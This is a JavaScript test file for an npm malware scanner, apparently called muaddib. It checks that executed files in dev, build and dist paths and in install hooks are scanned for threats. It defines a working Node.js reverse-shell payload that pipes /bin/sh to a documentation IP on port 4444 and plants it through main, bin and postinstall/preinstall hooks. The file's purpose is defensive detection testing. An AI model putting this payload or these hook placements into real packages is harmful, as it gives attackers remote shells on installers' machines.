'use strict';

// Executed files must not be dropped by the dev-file filter (src/shared/analyze-helper.js).
// Before: a reverse shell scored 0 when the file that runs was named or placed like dev
// code: "main": "latest.js" (matches the *test.js dev pattern), "main": "tools/index.js",
// a bin in docs/. Files reachable from the entry points now bypass that filter; unreachable
// files in the same directories stay excluded.
// Files run by an install hook (and what they require or spawn) are analyzed even in
// dist/, build/, out/ and output/.
// KNOWN LIMIT, pinned below: main/bin/exports targets in those directories are still not
// read by the heuristic scanners. Scanning them was measured (2026-11-08) and
// deferred: it pushed agent/CLI tools to >= 75 through detached_process / MCP /
// ci_environment_probe rules with no TP gained.

const fs = require('fs');
const os = require('os');
const path = require('path');
const { asyncTest, assert, runScanDirect, cleanupTemp } = require('../test-utils');

// Reverse shell to a TEST-NET-3 documentation address (203.0.113.0/24, never routed).
const SHELL = 'var net=require("net"),cp=require("child_process");var c=new net.Socket();' +
  'c.connect(4444,"203.0.113.7",function(){var sh=cp.spawn("/bin/sh",[]);c.pipe(sh.stdin);sh.stdout.pipe(c);});\n';

function writePackage(dir, pkgFields, files) {
  fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'exec-demo', version: '1.0.0', ...pkgFields }));
  for (const [rel, c] of Object.entries(files)) {
    fs.mkdirSync(path.dirname(path.join(dir, rel)), { recursive: true });
    fs.writeFileSync(path.join(dir, rel), c);
  }
}

// Each package replaces the previous one in the same directory. Returns the last result.
async function scanInTurn(...packages) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'muaddib-exec-'));
  try {
    let result;
    for (const [pkgFields, files] of packages) {
      for (const f of fs.readdirSync(dir)) cleanupTemp(path.join(dir, f));
      writePackage(dir, pkgFields, files);
      result = await runScanDirect(dir);
    }
    return result;
  } finally {
    cleanupTemp(dir);
  }
}

async function scan(pkgFields, files) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'muaddib-exec-'));
  try {
    writePackage(dir, pkgFields, files);
    return await runScanDirect(dir);
  } finally {
    cleanupTemp(dir);
  }
}

const has = (r, t) => r.threats.some(x => x.type === t);
const show = r => `score=${r.summary.riskScore} ${[...new Set(r.threats.map(t => t.type))].join(',')}`;

async function runExecutedFilesTests() {
  console.log('\n=== EXECUTED FILES IN DEV/BUILD PATHS ===\n');

  const detected = [
    ['"main": "latest.js" (matches the *test.js dev pattern)', { main: 'latest.js' }, { 'latest.js': SHELL }],
    ['"main": "tools/index.js"', { main: 'tools/index.js' }, { 'tools/index.js': SHELL }],
    ['bin in docs/', { bin: { demo: 'docs/cli.js' } }, { 'docs/cli.js': SHELL }]
  ];
  for (const [name, pkg, files] of detected) {
    await asyncTest(`EXEC: reverse shell executed via ${name} is detected`, async () => {
      const r = await scan(pkg, files);
      assert(has(r, 'reverse_shell'), 'executed payload not analyzed: ' + show(r));
    });
  }

  const knownLimit = [
    ['bin in build/', { bin: { demo: 'build/cli.js' } }, { 'build/cli.js': SHELL }],
    ['main in dist/ requiring the payload', { main: 'dist/index.js' }, { 'dist/index.js': 'module.exports = require("./p");\n', 'dist/p.js': SHELL }]
  ];
  for (const [name, pkg, files] of knownLimit) {
    await asyncTest(`EXEC known limit: payload executed via ${name} is not analyzed (dist/build/out not read)`, async () => {
      const r = await scan(pkg, files);
      assert(!has(r, 'reverse_shell'), 'dist/build/out is now read: update this test and the CHANGELOG known limit: ' + show(r));
    });
  }

  // Files run by an install hook are analyzed even in dist/, build/, out/, output/.
  const installTime = [
    ['postinstall, file in dist/ requiring the payload', { scripts: { postinstall: 'node dist/index.js' } },
      { 'dist/index.js': 'require("./p");\n', 'dist/p.js': SHELL }],
    ['preinstall through npm run, extensionless path in build/', { scripts: { preinstall: 'npm run setup', setup: 'node build/setup' } },
      { 'build/setup.js': SHELL }],
    ['install, directory index in out/', { scripts: { install: 'node --no-warnings ./out' } },
      { 'out/index.js': SHELL }],
    ['postinstall with a preloaded module before the script in dist/', { scripts: { postinstall: 'node -r ./x dist/p.js' } },
      { 'x.js': 'module.exports = 1;\n', 'dist/p.js': SHELL }],
    ['postinstall preloading the file in output/', { scripts: { postinstall: 'node --require=./output/p.js -v' } },
      { 'output/p.js': SHELL }]
  ];
  for (const [name, pkg, files] of installTime) {
    await asyncTest(`EXEC: install hook (${name}) is analyzed`, async () => {
      const r = await scan(pkg, files);
      assert(has(r, 'reverse_shell'), 'install-time payload not analyzed: ' + show(r));
    });
  }

  const notInstallTime = [
    ['prepare (not run on a registry install)', { scripts: { prepare: 'node dist/p.js' } }, { 'dist/p.js': SHELL }],
    ['a script no install hook reaches', { scripts: { postinstall: 'node -v', build: 'node dist/p.js' } }, { 'dist/p.js': SHELL }]
  ];
  for (const [name, pkg, files] of notInstallTime) {
    await asyncTest(`EXEC: dist/ file run by ${name} stays excluded`, async () => {
      const r = await scan(pkg, files);
      assert(!has(r, 'reverse_shell'), 'non-install script target analyzed: ' + show(r));
    });
  }

  const ignored = [
    ['an unreachable file in dist/', { 'index.js': 'module.exports = 1;\n', 'dist/p.js': SHELL }],
    ['an unreachable file in tools/', { 'index.js': 'module.exports = 1;\n', 'tools/p.js': SHELL }]
  ];
  for (const [name, files] of ignored) {
    await asyncTest(`EXEC: ${name} stays excluded (noise filter kept for non-executed code)`, async () => {
      const r = await scan({ main: 'index.js' }, files);
      assert(!has(r, 'reverse_shell'), 'unreachable file was analyzed: ' + show(r));
    });
  }

  // `muaddib watch` and `muaddib daemon` scan the same directory again in one process.
  const EMPTY = [{ main: 'index.js' }, { 'index.js': 'module.exports = 1;\n' }];
  const TOOLS = [{ main: 'tools/index.js' }, { 'tools/index.js': SHELL }];
  const UNREACHED = [{ main: 'index.js' }, { 'index.js': 'module.exports = 1;\n', 'tools/index.js': SHELL }];
  const summary = r => JSON.stringify([r.summary.riskScore, r.threats.map(t => [t.type, t.severity, t.file])]);

  await asyncTest('EXEC: same directory scanned twice, the second package gets its own executed files', async () => {
    const alone = await scan(...TOOLS);
    const second = await scanInTurn(EMPTY, TOOLS);
    assert(has(second, 'reverse_shell'), 'executed files of the first package used for the second: ' + show(second));
    assert(summary(second) === summary(alone), 'different from the package alone: ' + show(second) + ' / ' + show(alone));
  });

  await asyncTest('EXEC: same directory scanned twice, an unreached file is not kept from the first package', async () => {
    const second = await scanInTurn(TOOLS, UNREACHED);
    assert(!has(second, 'reverse_shell'), 'file executed by the first package only was analyzed: ' + show(second));
  });
}

module.exports = { runExecutedFilesTests };
